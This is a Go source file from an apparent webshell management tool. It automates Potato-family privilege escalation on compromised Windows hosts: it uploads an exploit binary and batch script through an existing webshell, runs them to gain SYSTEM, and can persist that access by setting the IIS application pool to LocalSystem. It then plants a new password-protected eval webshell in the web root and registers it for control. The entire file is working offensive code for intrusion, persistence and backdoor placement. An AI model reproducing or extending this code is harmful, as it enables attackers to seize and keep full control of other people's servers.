package api

import (
	"aspartame/internal/engine"
	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/generator"
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"aspartame/internal/store"
	"context"
	"errors"
	"log/slog"
	"strconv"
	"strings"
	"time"
)

// runPotatoJob 是完整的后台提权流程。
func (s *Server) runPotatoJob(job *potatoJob, req potatoRequest) {
	ctx, cancel := context.WithTimeout(context.Background(), potatoJobTimeout)
	defer cancel()

	card, err := s.engine.Card(ctx, job.Card)
	if err != nil {
		job.fail("读取卡片失败: " + err.Error())
		return
	}
	tool, ok := potato.Get(req.Tool)
	if !ok {
		job.fail("未知工具: " + req.Tool)
		return
	}

	job.setStage(potatoStageDetecting, "正在识别目标环境、特权与 IIS 应用池…")
	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	job.mu.Lock()
	job.Env = env
	job.AppPool = env.AppPool
	job.mu.Unlock()
	if !env.Windows {
		job.fail("目标不是 Windows，Potato 家族提权不可用")
		return
	}
	if !env.IsSystem && !env.Impersonate && !env.AssignPrimary {
		job.fail("当前用户没有 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege，Potato 家族提权不可用")
		return
	}
	slog.Info("potato: 环境", "job", job.ID, "card", card.Name, "tool", tool.ID,
		"user", env.User, "system", env.IsSystem,
		"impersonate", env.Impersonate, "assignPrimary", env.AssignPrimary, "debug", env.Debug,
		"build", env.Build, "arch", env.Arch, "iis", env.IIS, "appPool", env.AppPool,
		"spooler", env.Spooler, "dotnet4", env.DotNet4, "aie", env.AlwaysInstallElevated)

	asset, err := potato.EnsureTool(s.opts.DataDir, tool, env.Arch, env.DotNet4, env.Build)
	if err != nil {
		job.fail(err.Error())
		return
	}
	data, err := readLocalFile(asset.Path)
	if err != nil {
		job.fail("读取本地工具失败: " + err.Error())
		return
	}

	job.setStage(potatoStageUploading, "正在上传 "+asset.Name+" 与执行脚本…")
	id := strings.ReplaceAll(job.ID, "-", "")
	if len(id) > 12 {
		id = id[:12]
	}
	var dir, remoteTool, batPath, toolLog, whoFile, outFile, exitFile string
	var lastErr string
	for _, candidate := range potatoDirCandidates(req.Dir, card, env) {
		if res := s.engine.Files().Mkdir(ctx, card, candidate); !res.Success {
			lastErr = res.Message
			continue
		}
		rt := privesc.RemoteJoin(candidate, "pa_"+id+".exe")
		bp := privesc.RemoteJoin(candidate, "pb_"+id+".bat")
		if res := s.potatoUpload(ctx, card, rt, data, job.currentTransferID()); !res.Success {
			lastErr = "上传工具失败: " + res.Message
			s.potatoDelete(ctx, card, rt, bp)
			continue
		}
		batch := potato.BuildExecBatch(potato.ExecBatch{
			WhoFile:   winPath(privesc.RemoteJoin(candidate, "pw_"+id+".txt")),
			OutFile:   winPath(privesc.RemoteJoin(candidate, "po_"+id+".txt")),
			ExitFile:  winPath(privesc.RemoteJoin(candidate, "px_"+id+".txt")),
			GrantUser: env.User,
		})
		if res := s.potatoUpload(ctx, card, bp, batch, job.currentTransferID()); !res.Success {
			lastErr = "上传执行脚本失败: " + res.Message
			s.potatoDelete(ctx, card, rt, bp)
			continue
		}
		dir = candidate
		remoteTool = rt
		batPath = bp
		toolLog = privesc.RemoteJoin(candidate, "pl_"+id+".txt")
		whoFile = privesc.RemoteJoin(candidate, "pw_"+id+".txt")
		outFile = privesc.RemoteJoin(candidate, "po_"+id+".txt")
		exitFile = privesc.RemoteJoin(candidate, "px_"+id+".txt")
		break
	}
	if dir == "" {
		if lastErr == "" {
			lastErr = "没有可用的远端目录"
		}
		job.fail("准备远端文件失败: " + lastErr)
		return
	}
	job.mu.Lock()
	job.Dir, job.RemoteTool, job.BatPath, job.ToolLog = dir, remoteTool, batPath, toolLog
	job.WhoFile, job.OutFile, job.ExitFile = whoFile, outFile, exitFile
	job.mu.Unlock()
	slog.Info("potato: 目标文件就绪", "job", job.ID, "card", card.Name,
		"tool", remoteTool, "batch", batPath, "whoFile", whoFile, "outFile", outFile, "exitFile", exitFile)

	job.setStage(potatoStageRunning, "正在以 SYSTEM 身份执行 "+tool.Name+"…")
	cmdPath := strings.TrimRight(env.SystemRoot, `\`) + `\System32\cmd.exe`
	args, err := potato.BuildArgs(tool.ID, potato.Options{
		CmdPath: cmdPath, BatPath: winPath(batPath),
		ListenPort: req.ListenPort, CLSID: req.CLSID, Redirector: req.Redirector,
	})
	if err != nil {
		job.fail(err.Error())
		return
	}
	toolOut, runErr := s.potatoRunTool(ctx, card, potato.BuildCommand(winPath(remoteTool), args), toolLog, potatoToolTimeout)
	job.mu.Lock()
	job.Output = toolOut
	job.mu.Unlock()
	if runErr != "" {
		job.mu.Lock()
		job.Warning = "工具输出: " + runErr
		job.mu.Unlock()
	}

	job.setStage(potatoStageVerifying, "正在读取 whoami 验证是否拿到 SYSTEM…")
	who, ok, _ := s.potatoWaitWhoamiAfterTool(ctx, card, whoFile, toolLog, toolOut)
	if !ok {
		// whoami 是批处理第一条命令；它没出现说明工具根本没拉起 cmd。
		// 重新读日志（首次读取通常只有 Testing 和几个点）并清掉卡住的进程。
		finalLog := s.potatoToolFailureLog(ctx, card, remoteTool, toolLog)
		msg := "未读到 whoami 结果：Potato 工具未拿到 SYSTEM（检查 CLSID/Spooler/杀软拦截）"
		if finalLog != "" {
			job.mu.Lock()
			job.Output = finalLog
			job.mu.Unlock()
			msg += "；工具输出：" + clipText(lastNonEmptyLine(finalLog), 200)
		}
		slog.Warn("potato: 未读到 whoami", "job", job.ID, "card", card.Name, "tool", tool.ID,
			"firstBytes", len(toolOut), "firstTail", tailText(toolOut, 400),
			"finalBytes", len(finalLog), "finalTail", tailText(finalLog, 800), "runErr", runErr)
		s.potatoLogFileStates(ctx, card, map[string]string{
			"whoami": whoFile, "output": outFile, "exitCode": exitFile, "toolLog": toolLog,
		})
		effPort := req.ListenPort
		if effPort == 0 {
			effPort = 9999
		}
		s.potatoDiagnose(ctx, card, remoteTool, effPort)
		job.fail(msg)
		return
	}
	who = strings.TrimSpace(who)
	job.mu.Lock()
	job.WhoAmI = who
	job.Output = strings.TrimSpace(job.Output)
	job.mu.Unlock()
	if !potato.IsSystemUser(who) {
		job.fail("提权未成功，whoami 返回：" + clipText(who, 300))
		return
	}

	systemNow := env.IsSystem
	if req.PersistIIS {
		if !env.IIS || env.AppPool == "" || !env.AppCmd {
			job.mu.Lock()
			job.Warning = joinWarnings(job.Warning, "目标不是可管理的 IIS 工作进程，已跳过应用池持久化")
			job.mu.Unlock()
		} else {
			ok, warning := s.potatoPersistIIS(ctx, job, card, tool, req, dir, id, cmdPath)
			if warning != "" {
				job.mu.Lock()
				job.Warning = joinWarnings(job.Warning, warning)
				job.mu.Unlock()
			}
			if !ok {
				// 持久化没成功也保留提权结果；只是不能建高权限壳。
				systemNow = false
			} else {
				systemNow = true
			}
		}
	}

	if req.CreateShell {
		if !systemNow {
			job.mu.Lock()
			job.Warning = joinWarnings(job.Warning, "未确认 SYSTEM，已跳过生成新 webshell")
			job.mu.Unlock()
		} else {
			job.setStage(potatoStageCreating, "正在生成高权限 webshell 并建卡…")
			if err := s.potatoCreateShell(ctx, job, card, req); err != nil {
				job.mu.Lock()
				job.Warning = joinWarnings(job.Warning, "生成新壳失败: "+err.Error())
				job.mu.Unlock()
			}
		}
	}

	job.mu.Lock()
	job.Stage = potatoStageDone
	job.Message = "提权完成"
	job.EndedAt = time.Now()
	persisted, newCard := job.Persisted, job.NewCard
	job.mu.Unlock()
	slog.Info("potato: 提权完成", "job", job.ID, "card", card.Name, "tool", tool.ID,
		"persisted", persisted, "newCard", newCard)
}

// potatoPersistIIS 用 SYSTEM 身份修改应用池并回收；返回是否验证到 SYSTEM。
func (s *Server) potatoPersistIIS(
	ctx context.Context, job *potatoJob, card *model.Card, tool potato.Tool,
	req potatoRequest, dir, id, cmdPath string,
) (bool, string) {
	job.mu.Lock()
	env := job.Env
	remoteTool := job.RemoteTool
	job.mu.Unlock()
	job.setStage(potatoStagePersisting, "正在把应用池 "+env.AppPool+" 改为 LocalSystem 并回收…")

	persistOut := privesc.RemoteJoin(dir, "pp_"+id+".txt")
	persistDone := privesc.RemoteJoin(dir, "pd_"+id+".txt")
	persistOrig := privesc.RemoteJoin(dir, "pg_"+id+".txt")
	persistUser := privesc.RemoteJoin(dir, "pu_"+id+".txt")
	persistBat := privesc.RemoteJoin(dir, "pc_"+id+".bat")
	toolLog := privesc.RemoteJoin(dir, "pr_"+id+".txt")
	job.mu.Lock()
	job.PersistOut, job.PersistDone, job.PersistOrig, job.PersistUser = persistOut, persistDone, persistOrig, persistUser
	job.PersistBat, job.PersistLog = persistBat, toolLog
	job.mu.Unlock()

	batch := potato.BuildPersistBatch(potato.PersistBatch{
		AppPool: env.AppPool, Identity: "LocalSystem",
		OriginalFile: winPath(persistOrig), OriginalUserFile: winPath(persistUser),
		OutFile: winPath(persistOut), DoneFile: winPath(persistDone), DelaySeconds: 3,
	})
	if res := s.potatoUpload(ctx, card, persistBat, batch, job.currentTransferID()); !res.Success {
		return false, "上传持久化脚本失败: " + res.Message
	}
	args, err := potato.BuildArgs(tool.ID, potato.Options{
		CmdPath: cmdPath, BatPath: winPath(persistBat),
		ListenPort: req.ListenPort, CLSID: req.CLSID, Redirector: req.Redirector,
	})
	if err != nil {
		return false, err.Error()
	}
	toolOut, runErr := s.potatoRunTool(ctx, card, potato.BuildCommand(winPath(remoteTool), args), toolLog, potatoToolTimeout)
	job.mu.Lock()
	job.Output = joinOutput(job.Output, toolOut)
	if runErr != "" {
		job.Warning = joinWarnings(job.Warning, "持久化工具输出: "+runErr)
	}
	job.mu.Unlock()

	if _, ok := s.potatoWaitText(ctx, card, persistDone, potatoPersistWait); !ok {
		return false, "持久化脚本未写完完成标记（appcmd 可能被拦截或应用池无权限）"
	}
	orig, _ := s.potatoWaitText(ctx, card, persistOrig, 5*time.Second)
	origUser, _ := s.potatoWaitText(ctx, card, persistUser, 5*time.Second)
	original := potato.ParseAppPoolIdentity(orig)
	job.mu.Lock()
	job.OriginalID = original
	job.OriginalUser = lastNonEmptyLine(origUser)
	job.mu.Unlock()

	// 回收后 worker 会被替换；给新进程几秒钟，然后反复用 whoami 确认。
	who, ok := s.potatoWaitWhoAmI(ctx, card, 20)
	if !ok || !potato.IsSystemUser(who) {
		out := ""
		if text, _, _, err := s.engine.Files().ReadText(ctx, card, persistOut); err == nil {
			out = strings.TrimSpace(text)
		}
		return false, "应用池已尝试修改，但回收后 whoami 不是 SYSTEM：" + clipText(strings.TrimSpace(who+" "+out), 300)
	}
	job.mu.Lock()
	job.Persisted = true
	job.WhoAmI = strings.TrimSpace(who)
	job.mu.Unlock()
	return true, ""
}

// potatoCreateShell 生成一个同语言的新 webshell，上传到 Web 目录并自动建卡。
func (s *Server) potatoCreateShell(ctx context.Context, job *potatoJob, card *model.Card, req potatoRequest) error {
	lang, err := generator.ParseLang(card.Type)
	if err != nil {
		return errors.New("当前 WebShell 语言不支持自动生成: " + err.Error())
	}
	// Generate 只接受对外加密方式；NONE_EVAL 是模板内部的哨兵值。
	// PHP 的 EVAL 是带密码的 $_POST eval 壳；非 PHP 仍是无参数最简壳。
	enc := generator.EncEval
	pwd := ""
	if lang == generator.LangPHP {
		pwd = randomHex(8)
	}
	res, err := generator.Generate(generator.Params{Lang: lang, Encrypt: enc, Password: pwd})
	if err != nil {
		return err
	}

	webRoot := fileops.StripShellFilename(strings.TrimSpace(card.WebshellDir))
	// 与 webshell 上传同一口径：卡片缓存可能是旧错误探针值，而 webRoot 是
	// guessUploadedURL 的校准基准，故每次都复探 Workspace()（含对旧壳的
	// Exists 验证与 URL 段推导），探失败才回落缓存值。
	if ws, werr := s.engine.Files().Workspace(ctx, card); werr == nil {
		if v := fileops.StripShellFilename(strings.TrimSpace(ws)); v != "" {
			webRoot = v
		}
	}
	shellDir := strings.TrimSpace(req.ShellDir)
	if shellDir == "" {
		shellDir = webRoot
	}
	if shellDir == "" {
		return errors.New("无法确定 Web 可写目录，请填写 shellDir")
	}
	if mk := s.engine.Files().Mkdir(ctx, card, shellDir); !mk.Success {
		return errors.New("创建新壳目录失败: " + mk.Message)
	}

	var remotePath, filename string
	for i := 0; i < 5; i++ {
		filename = randomHex(6) + res.Ext
		if verr := validateUploadFilename(lang, filename); verr != nil {
			return verr
		}
		remotePath = joinRemotePath(shellDir, filename)
		if exists, _ := s.engine.Files().Exists(ctx, card, remotePath); !exists {
			break
		}
		remotePath = ""
	}
	if remotePath == "" {
		return errors.New("无法生成不冲突的文件名")
	}
	if up := s.potatoUpload(ctx, card, remotePath, []byte(res.Code), job.currentTransferID()); !up.Success {
		return errors.New("上传新壳失败: " + up.Message)
	}
	remoteDir := remoteDirOf(remotePath)
	newURL := strings.TrimSpace(req.ShellURL)
	if newURL == "" {
		newURL = guessUploadedURL(card.URL, webRoot, remoteDir, filename)
	}
	job.mu.Lock()
	job.NewPath = remotePath
	job.NewURL = newURL
	job.NewPassword = pwd
	job.mu.Unlock()
	if newURL == "" {
		return errors.New("新壳已上传，但无法从当前 URL 推导访问地址；请手动建卡: " + remotePath)
	}

	name := strings.TrimSpace(req.ShellName)
	if name == "" {
		name = card.Name + "_system"
	}
	found := false
	for i := 0; i < 8 && !found; i++ {
		candidate := name
		if i > 0 {
			candidate = name + "_" + strconv.Itoa(i+1)
		}
		_, err := s.store.GetCardByName(ctx, candidate)
		switch {
		case errors.Is(err, store.ErrNotFound):
			name = candidate
			found = true
		case err != nil:
			return errors.New("检查卡片名失败: " + err.Error())
		}
	}
	if !found {
		return errors.New("同名卡片过多，请手动填写新卡片名")
	}

	// PHP 的 EVAL 现在是带密码的 $_POST 表单壳，非 PHP 仍是无传参最简壳；
	// 两者都直接使用 EVAL 协议，不再降级成空加密器。
	encryptor := string(enc)
	charset := strings.TrimSpace(card.Charset)
	if charset == "" {
		charset = "UTF-8"
	}
	newCard := &model.Card{
		Name: name, URL: newURL, Type: string(lang), Charset: charset,
		Encryptor: encryptor, Password: pwd,
		Group: card.Group, Remark: "Potato 提权自动创建（SYSTEM）",
		WebshellDir: remoteDir, CustomHeader: card.CustomHeader,
		UseProxy: card.UseProxy, ProxyHost: card.ProxyHost, ProxyPort: card.ProxyPort,
		ProxyUsername: card.ProxyUsername, ProxyPassword: card.ProxyPassword,
		ProxyTemplateName: card.ProxyTemplateName,
	}
	if _, err := s.store.AddCard(ctx, newCard); err != nil {
		return errors.New("建卡失败: " + err.Error())
	}
	probeCtx, cancel := context.WithTimeout(ctx, 45*time.Second)
	defer cancel()
	pr := s.engine.Probe(probeCtx, newCard, engine.ExecOptions{})
	job.mu.Lock()
	job.NewCard = name
	job.mu.Unlock()
	if !pr.OK {
		return errors.New("卡片已建，但测试连接失败；请检查 URL：" + newURL)
	}
	_ = s.store.UpdateCardRuntimeInfo(ctx, name, pr.Fields["os"],
		time.Now().Format("2006-01-02 15:04:05"), "", strings.ToLower(strings.TrimSpace(pr.Fields["exec"])))
	return nil
}
